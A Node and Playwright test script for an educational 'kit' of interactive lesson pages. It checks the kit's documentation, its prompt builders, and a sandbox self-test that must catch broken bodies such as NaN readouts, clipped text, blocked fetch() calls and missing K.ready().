#!/usr/bin/env node
// Kit, sandbox host and interactive builder tests (app/kit, 32-sandbox.js, 33-interactive.js).
// A plain node script: builds a partial page (core + 32 + 33), drives it with Playwright through
// tools/harness, and exits non-zero on any failure. Screenshots of every exemplar at 360 / 1280 px,
// light and dark, opening and moved, land in tests/out/kit/ for review by eye.
//   node tests/e2e/kit.spec.mjs
import { openApp, taskOf, ROOT } from '../../tools/harness/page.mjs';
import { movedValue } from '../../tools/eval/render.mjs';
import { readFileSync, readdirSync, mkdirSync, writeFileSync } from 'node:fs';
import { join } from 'node:path';
import { spawnSync } from 'node:child_process';
import { pathToFileURL } from 'node:url';
import { chromium } from '/opt/node22/lib/node_modules/playwright/index.mjs';

const OUT = join(ROOT, 'tests', 'out');
const PAGE = join(OUT, 'kit.html');
const SHOTS = join(OUT, 'kit');
mkdirSync(SHOTS, { recursive: true });

let passed = 0;
const failures = [];
function expect(name, ok, detail) {
  if (ok) { passed++; console.log('  ok   ' + name); return; }
  failures.push(name);
  const d = detail === undefined ? '' : (typeof detail === 'string' ? detail : JSON.stringify(detail));
  console.log('  FAIL ' + name + (d ? '\n       ' + d.slice(0, 900) : ''));
}
const section = (t) => console.log('\n' + t);
const near = (a, b, tol) => Math.abs(a - b) <= tol;

// ---------- build ----------
const built = spawnSync(process.execPath, [join(ROOT, 'tools', 'build.mjs'), '--only', '32,33', '--out', PAGE], { encoding: 'utf8' });
if (built.status !== 0) { console.error(built.stdout, built.stderr); process.exit(1); }
console.log(built.stdout.trim());

// ---------- static checks ----------
section('static');
const kitJs = readFileSync(join(ROOT, 'app', 'kit', 'kit.js'), 'utf8');
const kitMd = readFileSync(join(ROOT, 'app', 'kit', 'KIT.md'), 'utf8');
expect('kit.js has no closing script tag or HTML comment opener', !/<\/script|<!--/i.test(kitJs));
const words = kitMd.split(/\s+/).filter(Boolean).length;
// 2250: room for the short wide-mode note (two columns on a laptop, 8 Dec).
expect('KIT.md is at most 2250 words (' + words + ')', words <= 2250);
const exDir = join(ROOT, 'app', 'kit', 'examples');
const examples = readdirSync(exDir).filter((f) => f.endsWith('.html')).sort().map((f) => {
  const body = readFileSync(join(exDir, f), 'utf8');
  const m = body.split('\n')[0].match(/<!--\s*kind:\s*([a-z-]+)\s*-->/i);
  return { name: f.replace(/\.html$/, ''), kind: m && m[1], body };
});
expect('exemplars declare their kind on line 1', examples.length >= 3 && examples.every((e) => e.kind), examples.map((e) => e.name + ':' + e.kind));
expect('exemplars cover every idea kind but skill', ['quantity', 'process', 'mechanism', 'structure', 'history', 'concept'].every((k) => examples.some((e) => e.kind === k)), examples.map((e) => e.kind));
// Panel change 3 (i): compound growth is a quantity page; the mechanism exemplar has Dan cause
// the effect with his own hand (K.drag), its motion started by that push (K.anim with no Play button).
const mech = examples.find((e) => e.kind === 'mechanism');
expect('compound-growth is tagged quantity, and the mechanism exemplar is a hands-on one (K.drag, K.anim({ button: false }), a setting where nothing happens)',
  examples.find((e) => e.name === 'compound-growth').kind === 'quantity' && examples.filter((e) => e.kind === 'mechanism').length === 1 &&
  /K\.drag\(/.test(mech.body) && /K\.anim\(\{ button: false/.test(mech.body) && /stays put/.test(mech.body), examples.map((e) => e.name + ':' + e.kind));
// Panel change 14 (b): one short caption sentence, no formula restated, nothing it leaves out.
const captions = examples.concat([{ name: 'KIT.md example', body: (kitMd.match(/```html\n([\s\S]*?)```/) || [])[1] || '' }]).map((e) => [e.name, ((e.body.match(/<p class="caption">([\s\S]*?)<\/p>/) || [])[1] || '').replace(/<[^>]+>/g, '')]);
expect('every exemplar caption (and the KIT.md example\'s) is one sentence of at most 20 words', captions.every(([, c]) => c && c.split(/\s+/).length <= 20 && !/\.\s+[A-Z]/.test(c.trim().replace(/\.$/, ''))), captions);
// Every CSS variable a body could see (kit.css :root) is documented, and every one the exemplars use exists.
const kitCss = readFileSync(join(ROOT, 'app', 'kit', 'kit.css'), 'utf8');
const rootVars = [...((kitCss.match(/:root\s*\{([\s\S]*?)\}/) || [])[1] || '').matchAll(/--k-([a-z0-9-]+)\s*:/g)].map((m) => m[1]).filter((v) => v !== 'fs' && v !== 'mono');
const undocumented = rootVars.filter((v) => !kitMd.includes('`' + v + '`') && !kitMd.includes('--k-' + v) && !(/^cat\d$/.test(v) && kitMd.includes('`cat1`-`cat4`')));
expect('KIT.md documents every kit CSS variable', !undocumented.length, undocumented);
const used = [...new Set(examples.concat([{ body: kitMd }]).flatMap((e) => [...e.body.matchAll(/var\(--k-([a-z0-9-]+)\)/g)].map((m) => m[1])))];
expect('the exemplars use only variables the kit defines', used.every((v) => rootVars.includes(v)), used.filter((v) => !rootVars.includes(v)));
const kitFlat = kitMd.replace(/\s+/g, ' ');
expect('KIT.md documents the new APIs and rules',
  ['k-after-move', 'K.afterMove', 'K.moved', 'afterMove: true', 'K.button', 'K.sound.tone', 'K.labels', 'K.stage', '`shade`', 'between', 'decimals', '`cat1`', 'amber-line', 'fill2'].every((w) => kitMd.includes(w)) &&
  /source` may ONLY be a URL from the lesson's own sources, and only on a check whose label restates what that source's quote says/.test(kitFlat) &&
  /Never describe colours by lightness/.test(kitFlat) && /conditionally/.test(kitFlat));
// Eval run 2 (panel changes 3, 7, 12, 14, 17, 19, 21): the rules the builder needs, in KIT.md.
expect('KIT.md carries the run-2 rules: legible labels, K.drag, snap, one control per action, 3-second answers, a short caption, timelines that run forward',
  ['K.drag(el, {control, toValue(x, y)})', 'snap?', '{avoid?}', 'Text 13-16 units, never under 12', 'pass `button: false` and call `play()` from that control',
    'within about 3 seconds of his first move', 'one short sentence, at most 20 words', 'A timeline runs forward', 'use `K.stepper` only when every step changes the drawing',
    'draw Y so Dan can watch it', 'swatch line dash', 'never gets another thing\'s colour'].every((w) => kitFlat.includes(w)),
  ['K.drag(el, {control, toValue(x, y)})', 'snap?', '{avoid?}', 'Text 13-16 units, never under 12', 'pass `button: false` and call `play()` from that control',
    'within about 3 seconds of his first move', 'one short sentence, at most 20 words', 'A timeline runs forward', 'use `K.stepper` only when every step changes the drawing',
    'draw Y so Dan can watch it', 'swatch line dash', 'never gets another thing\'s colour'].filter((w) => !kitFlat.includes(w)));
expect('KIT.md and the exemplars use no example from the run-2 eval topics', !/vaccin|antibod|headphone|noise.cancel|rainbow|refracti|bronze|\btin\b|copper/i.test(kitMd + examples.map((e) => e.body).join('')));
const kitExample = (kitMd.match(/```html\n([\s\S]*?)```/) || [])[1] || '';
expect('KIT.md contains a complete example', /K\.ready\(\)/.test(kitExample));
const pageHtml = readFileSync(PAGE, 'utf8');
expect('the build filled KIT_MD and KIT_EXAMPLES', !pageHtml.includes('@@KIT_MD@@') && !pageHtml.includes('@@KIT_EXAMPLES@@'));

// ---------- prompt builders in Node (tools/eval/prompts.mjs) ----------
section('prompts (node)');
const fx = join(OUT, 'kit-fixtures');
mkdirSync(fx, { recursive: true });
const topic = {
  id: 'jet', title: 'How jet engines work', query: 'how jet engines work', level: 'new',
  ideas: [
    { id: 'i1', title: 'Squeezing the air pays off', oneLine: 'More squeeze, more work from the same heat', deps: [], kind: 'quantity' },
    { id: 'i2', title: 'How a new engine gets approved', oneLine: 'The steps to certification', deps: ['i1'], kind: 'history' },
    { id: 'i3', title: 'Why the blades turn', oneLine: 'Hot gas pushes on them', deps: ['i1'], kind: 'mechanism' },
  ],
};
const lesson = {
  iid: 'i1', title: 'Squeezing the air pays off',
  predict: { q: 'Double the pressure ratio: does efficiency double?', options: ['Yes', 'No, it rises less'], reveal: 'It rises less.' },
  interactive: {
    brief: 'The one thing you should see is efficiency flattening out when you raise the pressure ratio', title: 'Pressure ratio and efficiency',
    controls: [{ id: 'r', label: 'Pressure ratio', min: 1, max: 50, step: 1, value: 8, unit: ':1' }],
    whatAmILookingAt: 'Ideal Brayton efficiency = 1 - r^(-(gamma-1)/gamma)', ignores: 'Friction and component losses',
    numbers: [{ label: 'gamma for air', value: 1.4, kind: 'constant', source: 1 }],
  },
  explain: { text: 'Squeezing the air first gives the hot gas more [[pressure]] to push the turbine with.[^1]' },
  say: { prompt: 'Why?', rubric: ['a', 'b'], model: 'm' },
  checks: [{ id: 'c1', type: 'target', q: 'Set the ratio so the ideal efficiency is 60%', control: 'r', output: 'eff', target: 60, tolerance: 1.5, why: 'w' }],
  sources: [{ n: 1, title: 'Brayton Cycle', url: 'https://www.grc.nasa.gov/www/k-12/airplane/brayton.html', quote: 'thermal efficiency depends on the pressure ratio' }],
  confidence: 'simplified',
};
writeFileSync(join(fx, 'topic.json'), JSON.stringify(topic, null, 2));
writeFileSync(join(fx, 'lesson.json'), JSON.stringify(lesson, null, 2));
writeFileSync(join(fx, 'body.html'), '<p>hi</p>\n<script>K.ready()</script>\n');
writeFileSync(join(fx, 'report.json'), JSON.stringify({ ok: false, errors: ['K.ready() was never called: call it once at the end of the script.'], overflow: false, checks: [{ label: 'x', ok: false, error: 'returned false' }], sweep: { ok: true, problems: [] }, controls: ['r'], readouts: [], outputs: [] }));
const cli = (args) => spawnSync(process.execPath, [join(ROOT, 'tools', 'eval', 'prompts.mjs'), ...args], { encoding: 'utf8', cwd: ROOT });
const p1 = cli(['build-interactive', '--topic', join(fx, 'topic.json'), '--idea', 'i1', '--lesson', join(fx, 'lesson.json')]);
expect('prompts.mjs build-interactive runs', p1.status === 0, p1.stderr);
expect('build prompt starts with TASK: build-interactive', p1.stdout.startsWith('TASK: build-interactive\n'));
expect('build prompt embeds the kit reference, brief, ids, sources and the quantity exemplar',
  p1.stdout.includes('K.control({id, label, min, max') && p1.stdout.includes('flattening out') && p1.stdout.includes('id "r"') &&
  p1.stdout.includes('reads "eff"') && p1.stdout.includes('grc.nasa.gov') && p1.stdout.includes('kind: quantity -->'));
expect('build prompt ends with the output format', /## Output\nReturn ONLY the body/.test(p1.stdout));
const p2 = cli(['build-interactive', '--topic', join(fx, 'topic.json'), '--idea', 'i2', '--lesson', join(fx, 'lesson.json')]);
const nearest = examples.some((e) => e.kind === 'history') ? 'history' : 'process';
expect('a history idea gets the ' + nearest + ' exemplar', p2.status === 0 && p2.stdout.includes('kind: ' + nearest + ' -->'), p2.stderr);
// Eval run 2 (panel changes 11, 14, 18, 19, 21): the build prompt's rules for this lesson.
expect('build prompt: a NEW learner gets rules in words, no formula beyond arithmetic',
  p1.stdout.includes('Dan is new to this topic. On the page (caption, labels, .say), say every rule in words; no formula beyond simple arithmetic (no cos, square roots, powers, logs'), p1.stdout.slice(0, 600));
expect('build prompt: snap for named settings, sources only on checks that restate their quote (outputs: tests/interactive.test.mjs)',
  p1.stdout.includes("add it to that slider's snap") && p1.stdout.includes("on a check whose label restates what that source's quote says"));
expect('build prompt: picture rules (draw the cause, mark the quantity, bands on the right axis, comparisons alike, reference lines keyed, only what the lesson names)',
  ['Draw the cause the explanation gives, not only its effect', "Mark the brief's one quantity on the picture itself", 'inputs across x, outputs across y',
    'Draw every comparison the explanation makes the same way', 'Give each reference line its own look', 'Draw only what the brief, the rule or the explanation names'].every((t) => p1.stdout.includes(t)));
expect('build and repair prompts use no example from the run-2 eval topics', !/vaccin|antibod|headphone|noise.cancel|rainbow|refracti|bronze|copper/i.test(p1.stdout + p2.stdout));
const p4 = cli(['build-interactive', '--topic', join(fx, 'topic.json'), '--idea', 'i3', '--lesson', join(fx, 'lesson.json')]);
expect('a mechanism idea gets the hands-on mechanism exemplar (K.drag, a motion with no Play button)', p4.status === 0 && p4.stdout.includes('kind: mechanism -->') && p4.stdout.includes("K.drag('#hand'") && !p4.stdout.includes('Compound interest'), p4.stderr);
const p3 = cli(['repair-interactive', '--topic', join(fx, 'topic.json'), '--idea', 'i1', '--lesson', join(fx, 'lesson.json'), '--html', join(fx, 'body.html'), '--report', join(fx, 'report.json')]);
expect('prompts.mjs repair-interactive runs', p3.status === 0, p3.stderr);
expect('repair prompt starts with TASK and lists the problems and the failing body',
  p3.stdout.startsWith('TASK: repair-interactive\n') && p3.stdout.includes('- Error: K.ready() was never called') &&
  p3.stdout.includes('- Check failed: "x"') && p3.stdout.includes('Missing output "eff"') && p3.stdout.includes('<p>hi</p>'));
expect('repair prompt says how to fix the new failures (small text, lines through labels, more labels than room, a readout\'s value elsewhere, contrast, colour names, a blank hole)',
  ['SVG text too small on a phone: font-size 13-16', 'pass that line in avoid', 'Text hard to read (contrast) or a colour name', 'A blank hole before Dan moves',
    'More labels than room (K.labels says avoid cannot be honoured): label fewer things', 'show the number in the readout alone'].every((t) => p3.stdout.includes(t)));
expect('repair prompt uses no example from the run-2 eval topics', !/vaccin|antibod|headphone|noise.cancel|rainbow|refracti|bronze|copper/i.test(p3.stdout));

// ---------- bodies used below ----------
// A tiny body with one slider, one readout and three passing checks; pieces can be swapped out.
function body(js, o = {}) {
  return (o.html || '') + '\n<div class="k-controls" id="c"></div><div class="k-readouts" id="o"></div>\n<script>\n' +
    "K.control({ id: 'a', label: 'A', min: 0, max: 1, step: 0.1, value: 0.5, into: '#c' });\n" +
    "K.readout({ id: 'y', label: 'Y', into: '#o' });\n" + js + '\n' +
    (o.noChecks ? '' : "K.check('one', () => true); K.check('two', () => true); K.check('three', () => true, { source: 'https://example.org/ref' });\n") +
    (o.noReady ? '' : 'K.ready();\n') + '</script>\n';
}
const plain = "K.model((p) => ({ y: p.a * 2 }));";
// A six-option choice whose model breaks at one option.
const choiceBody = '<div class="k-controls" id="c"></div><div class="k-readouts" id="o"></div><script>\n' +
  "K.choice({ id: 'pick', label: 'Pick', value: 1, options: ['a', 'b', 'c', 'd', { value: 'e', label: 'Label E' }, 'f'], into: '#c' });\n" +
  "K.readout({ id: 'y', label: 'Y', into: '#o' });\n" +
  "K.model((p) => ({ y: p.pick === 'e' ? NaN : 1 }));\n" +
  "K.check('one', () => true); K.check('two', () => true); K.check('three', () => true);\nK.ready();\n</script>";


// ---------- broken bodies are caught (their own errors are expected, so a separate page) ----------
section('self-test catches broken bodies');
{
  const app = await openApp({ width: 360, height: 800, file: PAGE });
  await app.page.goto(app.url('#/'));
  await app.page.evaluate(() => U.rt.ready);
  const test = (html, o) => app.page.evaluate(([h, opts]) => U.sandbox.test(h, opts), [html, o || {}]);
  const has = (list, re) => (list || []).some((m) => re.test(m));

  let r = await test(body(plain));
  expect('a small correct body passes', r.ok && r.checks.length === 3 && r.widths.length === 3, r);
  expect('the report lists controls, readouts and model outputs', r.controls.join() === 'a' && r.readouts.join() === 'y' && r.outputs.join() === 'y', r);

  const thrown = body(plain + '\nnotAFunction();');
  r = await test(thrown);
  const line = thrown.split('\n').findIndex((l) => l.includes('notAFunction')) + 1;
  expect('an exception at load fails, naming the body line', !r.ok && has(r.errors, new RegExp('notAFunction.*\\(body line ' + line + '\\)')), r.errors);
  expect('...and reports that K.ready() was never reached', has(r.errors, /K\.ready\(\) was never called/), r.errors);

  r = await test(body("K.model((p) => ({ y: Math.sqrt(p.a - 0.6) }));"));
  expect('a NaN readout fails the sweep', !r.ok && has(r.sweep.problems, /readout "y" was given NaN/), r.sweep);
  r = await test(body("K.model((p) => ({ y: 1 / p.a }));"));
  expect('an Infinity readout fails and says where (a = 0.0)', !r.ok && has(r.sweep.problems, /readout "y" was given Infinity \(at a = 0\.0/), r.sweep);
  r = await test(body(plain, { html: '<div id="wide" style="width:600px">too wide</div>' }));
  expect('horizontal overflow fails and names the element', !r.ok && r.overflow && /div#wide/.test(r.overflowDetail || ''), r);
  r = await test(body(plain + "\nK.check('wrong on purpose', () => K.at({ a: 1 }).y === 3);"));
  const wrong = r.checks.find((c) => c.label === 'wrong on purpose');
  expect('a failing check fails the test', !r.ok && wrong && !wrong.ok && wrong.error === 'returned false', r.checks);
  r = await test(body(plain + "\nK.check('truthy is not true', () => 1);"));
  expect('a check must return exactly true', !r.ok && r.checks.some((c) => !c.ok && /returned 1/.test(c.error || '')), r.checks);
  r = await test(body(plain + "\nK.check('soft motion', () => { const e = K.el('span'); K.fade(e, 0.5); const half = e.style.opacity === '0.5' && e.style.transform === 'translate(0px, 3px)'; K.fade(e, 1);\n" +
    "  return half && e.style.opacity === '' && e.style.transform === '' && K.SOFT === 0.6 && K.arrive(0.9, 1) === 0 && K.near(K.arrive(1.3, 1), 0.5, 1e-9) && K.arrive(1.6, 1) === 1 &&\n" +
    "    K.arrive(Infinity, 5) === 1 && K.arrive(2, 1, 0) === 1 && K.ease(0) === 0 && K.ease(1) === 1 && K.ease(0.25) < 0.25; });"));
  expect('soft motion: K.arrive fades a part in over K.SOFT with K.ease, K.fade applies it, a finished picture is whole', r.ok, r.checks);
  r = await test(body(plain + "\nK.check('hidden, then shown', () => { const a = K.anim({ button: false, step: () => true }); a.play();\n" +
    "  const hide = (v) => { Object.defineProperty(document, 'hidden', { configurable: true, get: () => v }); document.dispatchEvent(new Event('visibilitychange')); };\n" +
    "  hide(true); const off = !a.playing(); hide(false); const on = a.playing(); a.pause(); hide(true); hide(false); const stays = !a.playing(); delete document.hidden; return off && on && stays; });"));
  expect('an animation the page\'s hiding paused carries on when it is shown again; one paused on purpose stays paused', r.ok, r.checks);
  r = await test(body(plain, { noReady: true }));
  expect('missing K.ready() fails', !r.ok && !r.ready && has(r.errors, /K\.ready\(\) was never called/), r);
  r = await test(body(plain, { noChecks: true }));
  expect('no checks at all fails', !r.ok && has(r.errors, /no K\.check/), r.errors);
  r = await test(body(plain, { html: '<img src="https://example.org/x.png" alt="">' }));
  expect('external resources fail', !r.ok && has(r.errors, /External resources are not allowed/), r.errors);
  r = await test(body(plain + "\nK.update((p) => { if (p.a > 0.9) throw new Error('boom at the top'); });"));
  expect('an update that throws at the end of the range fails, with the setting', !r.ok && has(r.sweep.problems, /K\.update threw .*boom at the top.*\(at a = 1\.0/), r.sweep);
  r = await test(body(plain + "\nK.update(() => { const t = performance.now(); while (performance.now() - t < 170) {} });"), { widths: [340], timeout: 20000 });
  expect('a slow update (> 150 ms) fails', !r.ok && has(r.sweep.problems, /an update took \d+ ms/), r.sweep);
  r = await test(body(plain + "\nconst pl = K.plot(K.el('div'), { x: { min: -1, max: 1 }, y: { min: 0, max: 1 } }); document.body.appendChild(pl.el);\nK.update(() => pl.draw({ series: [{ fn: (x) => Math.sqrt(x), label: 'root' }] }));"));
  expect('a plot fed NaN fails', !r.ok && has(r.sweep.problems, /series "root" has NaN/), r.sweep);
  r = await test(body(plain + "\nK.control({ id: 'b', label: 'B', min: 0, max: 1 });"));
  expect('a control never added to the page fails', !r.ok && has(r.sweep.problems, /control "b" was created but never added/), r.sweep);
  r = await test(body(plain + "\nK.control({ id: 'a', label: 'again', min: 0, max: 1, into: '#c' });"));
  expect('duplicate control ids fail', !r.ok && has(r.errors, /share the id "a"/), r.errors);
  r = await test(body(plain + "\nalert('hello');"));
  expect('alert() fails with a clear message', !r.ok && has(r.errors, /alert\(\) does not work/), r.errors);
  r = await test(body(plain + "\nfetch('https://example.org');"));
  expect('fetch() fails with a clear message', !r.ok && has(r.errors, /fetch\(\) is not available/), r.errors);
  r = await test('<p>' + 'x'.repeat(151 * 1024) + '</p>');
  expect('a body over 150 KB is rejected', !r.ok && has(r.errors, /too large/), r.errors);
  r = await test('<script>const t = Date.now(); while (Date.now() - t < 1500) {}</script>', { widths: [340], timeout: 600 });
  expect('a body that never answers times out as a failing report', !r.ok && has(r.errors, /did not load within/), r.errors);
  expect('srcdoc() refuses an oversized body', await app.page.evaluate(() => { try { U.sandbox.srcdoc('x'.repeat(160 * 1024)); return false; } catch (e) { return e.code === 'too_large'; } }));

  // Timeouts run on a clock that stops while the app is hidden or suspended.
  const slowReady = '<div class="k-controls" id="c"></div><script>K.control({ id: "a", label: "A", min: 0, max: 1, into: "#c" });' +
    "K.check('one', () => true); K.check('two', () => true); K.check('three', () => true); setTimeout(() => K.ready(), 1500);</script>";
  r = await test(slowReady, { widths: [340], timeout: 900 });
  expect('(control) a body that is ready after 1.5 s fails a 0.9 s budget while the app is visible', !r.ok && has(r.errors, /did not load within/), r.errors);
  r = await app.page.evaluate(async (h) => {
    Object.defineProperty(document, 'visibilityState', { configurable: true, get: () => 'hidden' });
    setTimeout(() => { delete document.visibilityState; }, 1800);
    return U.sandbox.test(h, { widths: [340], timeout: 900 });
  }, slowReady);
  expect('time while the app is hidden does not count: the same body passes', r.ok, r.errors);
  const late = await app.page.evaluate(() => new Promise((resolve) => {
    let fired = 0;
    U.sandbox.visibleTimeout(() => { fired = performance.now(); }, 800);
    const t = performance.now();
    while (performance.now() - t < 1200) {}            // the page is frozen (as when the phone suspends it)
    const thawed = performance.now();
    setTimeout(() => resolve({ wait: Math.round(fired - thawed), early: fired && fired < thawed }), 1200);
  }));
  expect('a timer that wakes up late counts the frozen time as one tick, so it never fires early', !late.early && late.wait >= 150, late);

  // Clipped text (cut off, ellipsised, spilling, outside an SVG, labels over each other).
  r = await test(body(plain, { html: '<div id="pill" style="width:80px;white-space:nowrap;overflow:hidden;text-overflow:ellipsis">lungs breathe air in</div>' }));
  expect('an ellipsised label fails as clipped text, naming it', !r.ok && has(r.clipped, /"lungs breathe air in" is cut off by <div#pill> \(shortened with "…"/), r.clipped);
  r = await test(body(plain, { html: '<div id="box" style="width:150px;height:22px;overflow:hidden;line-height:22px">one line, then a second line that is hidden</div>' }));
  expect('text cut off at the bottom of a fixed-height box fails', !r.ok && has(r.clipped, /cut off by <div#box> \(cut off at the bottom\)/), r.clipped);
  r = await test(body(plain + "\nK.update((p) => { document.getElementById('lab').textContent = p.a > 0.9 ? '181 for every 120 wobbles' : '3 for 2'; });",
    { html: '<div id="lab" style="width:120px;overflow:hidden;white-space:nowrap;font-weight:700"></div>' }));
  expect('text that clips only at the top of a slider is caught, with the setting', !r.ok && has(r.clipped, /"181 for every 120 wobbles" is cut off .*\(at a = 1\.0/), r.clipped);
  r = await test(body(plain, { html: '<div id="spill" style="width:60px;white-space:nowrap">a no-wrap line spilling out</div>' }));
  expect('a no-wrap line spilling out of its box fails', !r.ok && has(r.clipped, /spills out of <div#spill>/), r.clipped);
  r = await test(body(plain, { html: '<svg viewBox="0 0 100 40" width="100%"><text x="70" y="20" font-size="10">past the edge</text></svg>' }));
  expect('SVG text running outside its viewBox fails', !r.ok && has(r.clipped, /SVG text "past the edge" runs outside its drawing \(right by \d+px\)/), r.clipped);
  r = await test(body(plain + "\nK.update((p) => { document.getElementById('b2').setAttribute('x', p.a > 0.7 ? 32 : 75); });",
    { html: '<svg viewBox="0 0 120 40" width="100%"><text x="30" y="20" font-size="10">swap</text><text id="b2" x="75" y="20" font-size="10">drags back</text></svg>' }));
  expect('SVG labels printed over each other at some setting fail', !r.ok && has(r.clipped, /SVG labels "swap" and "drags back" are printed over each other \(at a = 0\.8/), r.clipped);
  // A word split across two lines (overflow-wrap breaking a word wider than its box) fails, at
  // the size under test and at Text size XL, which the self-test also sweeps; a break at a hyphen
  // or a space is fine.
  // Words in px boxes. "Potassium" in 1rem bold is measured here in the kit's own font stack
  // (its width depends on which font the machine has for system-ui: about 83 px at M with
  // Inter, 94 px with DejaVu Sans), and is a quarter wider at XL. The XL box sits halfway
  // between the two, so the word fits at M and splits only at XL, whatever the font.
  const kitFont = (kitCss.match(/--k-font:\s*([^;]+);/) || [])[1];
  const potassiumM = await app.page.evaluate((font) => {
    const b = document.createElement('b');
    b.textContent = 'Potassium';
    b.style.cssText = 'position:absolute;visibility:hidden;white-space:nowrap;font:700 16px/1 ' + font;
    document.body.appendChild(b);
    const w = b.getBoundingClientRect().width;
    b.remove();
    return w;
  }, kitFont);
  const xlBox = Math.round(potassiumM * 1.125) + 'px';
  const words = (w) => ['Potassium', 'Austria-Hungary'].map((t, i) => '<b' + (i ? '' : ' id="w"') + ' style="display:block;width:' + w + ';font-size:1rem">' + t + '</b>').join('');
  r = await test(body(plain, { html: words('50px') }));
  expect('a word split across two lines fails, naming the word and its room',
    !r.ok && has(r.clipped, /the word "Potassium" is split across two lines in <b#w> \(it needs \d+px and has 50px\) \(at the opening state/), r.clipped);
  r = await test(body(plain, { html: words(xlBox) }), { widths: [340] });
  expect('a word that splits only at Text size XL is caught there (the self-test sweeps XL too)',
    kitFont && potassiumM > 0 && !r.ok && has(r.clipped, /"Potassium" is split across two lines .*\(at Text size XL/) && !has(r.clipped, /\(at the opening state/), { box: xlBox, clipped: r.clipped });
  r = await test(body(plain, { html: words('6.5rem') }), { widths: [340] });
  expect('the same boxes sized in rem keep every word whole at XL; a break at a hyphen is fine', r.ok && !r.clipped.length, r.clipped);
  r = await test(body("K.model((p) => ({ y: p.a * 2, z: 1, w: 2, v: 3, u: 4 }));\n" +
    ['z:Electronegativity', 'w:Mass', 'v:Charge', 'u:Radius'].map((t) => "K.readout({ id: '" + t.split(':')[0] + "', label: '" + t.split(':')[1] + "', into: '#o' });").join(' ')), { widths: [720] });
  expect('a readout tile is never narrower than the longest word of its label', r.ok && !r.clipped.length, r.clipped);
  // Ordinary line breaks inside a "word" are not splits: Chinese and Japanese wrap between any two
  // characters, the browser hyphenates where the body asks it to (hyphens: auto), a soft hyphen is
  // a break, and break-all / overflow-wrap: anywhere break long codes on purpose. A Latin word
  // split by overflow-wrap is still caught, inside a Japanese sentence too.
  const wrapping = {
    'a Japanese sentence wider than its box': '<p lang="ja" style="font-size:1.25rem;line-height:1.6">ひらがなとカタカナと漢字を組み合わせて日本語の文章を書きます。</p>',
    'a Chinese sentence wider than its box': '<p lang="zh" style="font-size:1.25rem">汉字是中文的书写系统，每个字都代表一个音节和一个意思，句子之间没有空格。</p>',
    'hyphens: auto with a lang': '<p lang="en" style="hyphens:auto;width:90px">Electronegativity and photosynthesis</p>',
    'a soft hyphen': '<p style="width:6rem">Electro­negativity</p>',
    'a DNA string with word-break: break-all': '<p style="word-break:break-all;font-family:monospace">ATGCGTACGTTAGCATGCGTACGTTAGCATGCGTACGTTAGCATGCGTACGTTAGCATGCGTACGTTAGC</p>',
    'a hex string with overflow-wrap: anywhere': '<p style="overflow-wrap:anywhere;font-family:monospace">0x3fa94c2b7e1d0f5a8c6b3e2d1f0a9b8c7d6e5f4a3b2c1d0e</p>',
  };
  for (const [what, html] of Object.entries(wrapping)) {
    r = await test(body(plain, { html }), { widths: [340] });
    expect(what + ' wraps without failing the self-test (at M and XL)', r.ok && !r.clipped.length, r.clipped.concat(r.errors));
  }
  r = await test(body(plain, { html: '<b id="w" style="display:block;width:50px;font-size:1rem">Germany</b>' }), { widths: [340] });
  expect('"Germany" split across two lines still fails', !r.ok && has(r.clipped, /the word "Germany" is split across two lines in <b#w>/), r.clipped);
  r = await test(body(plain, { html: '<p lang="ja" style="width:120px">これは <b>Electronegativity</b> の説明です。</p>' }), { widths: [340] });
  expect('a Latin word split inside a Japanese sentence still fails (and only that word)',
    !r.ok && has(r.clipped, /the word "Electronegativity" is split/) && r.clipped.length === 1, r.clipped);
  // Common patterns that are not clipping.
  const fine = body(plain + "\nconst rr = K.readout({ id: 'words', label: 'Pattern', into: '#o' }); K.update(() => rr.set('181 for every 120'));",
    { html: '<div class="panel" style="overflow:hidden;border-radius:12px"><p>Rounded panel with ordinary wrapping text that is long enough to wrap onto several lines.</p></div>' +
      '<svg viewBox="0 0 200 60" width="100%" role="img" aria-label="x"><text x="0" y="12" font-size="12">top-left label</text><text x="200" y="58" text-anchor="end" font-size="12">bottom-right label</text>' +
      '<text x="100" y="35" text-anchor="middle" font-size="12" stroke="var(--k-bg)" stroke-width="3">halo</text><text x="100" y="35" text-anchor="middle" font-size="12">halo</text></svg>' +
      '<p class="caption" style="white-space:nowrap;overflow:hidden">short caption</p><button class="k-btn">A button</button><div class="k-bar-track" style="width:200px"><i style="width:50%"></i></div>' });
  r = await test(fine);
  expect('ordinary bodies (panels, edge labels, halos, long readout text) are not flagged', r.ok && !r.clipped.length, { clipped: r.clipped, errors: r.errors, sweep: r.sweep.problems });
  // A screen-reader-only live region is cut off on purpose (audit 3, #41).
  const live = (style) => body(plain + "\nK.update((p) => { K.$('#live').textContent = 'A is now ' + p.a.toFixed(1); });", { html: '<span id="live" aria-live="polite" style="' + style + '"></span>' });
  for (const [what, style] of [['clip: rect(0 0 0 0)', 'position:absolute;width:1px;height:1px;margin:-1px;overflow:hidden;clip:rect(0,0,0,0);white-space:nowrap'],
    ['clip-path: inset(50%)', 'position:absolute;width:1px;height:1px;overflow:hidden;clip-path:inset(50%)'],
    ['an off-screen 1 px box', 'position:absolute;left:-10000px;width:1px;height:1px;overflow:hidden']]) {
    r = await test(live(style), { widths: [340] });
    expect('a screen-reader-only live region (' + what + ') is not flagged as cut off', r.ok && !r.clipped.length, r.clipped);
  }
  // Diagonal timeline years only collide when the words themselves touch (audit 3, #42).
  const years = (gap) => '<svg viewBox="0 0 340 120" width="100%" role="img" aria-label="timeline"><line x1="20" y1="40" x2="330" y2="40" stroke="currentColor"/>' +
    ['1200 BCE', '1190 BCE', '1180 BCE', '1170 BCE', '1160 BCE', '1150 BCE', '1140 BCE'].map((y, i) => { const x = 75 + i * gap; return '<text x="' + x + '" y="52" font-size="12" text-anchor="end" transform="rotate(-45 ' + x + ' 52)">' + y + '</text>'; }).join('') + '</svg>';
  r = await test(body(plain, { html: years(42) }));
  expect('diagonal labels 42 units apart are not "printed over each other"', r.ok && !r.clipped.length, r.clipped);
  r = await test(body(plain, { html: years(6) }), { widths: [340] });
  expect('...but diagonal labels that do touch still fail', !r.ok && has(r.clipped, /SVG labels "1200 BCE" and "1190 BCE" are printed over each other/), r.clipped);

  // The model's outputs are numbers or short strings.
  r = await test(body("K.model((p) => ({ y: p.a, order: ['x', 'y'] }));"));
  expect('a model output that is a list fails', !r.ok && has(r.sweep.problems, /returned an array for "order"/), r.sweep);

  // A broken value anywhere Dan reads it fails, not only in a readout or a plot (audit 3, #17).
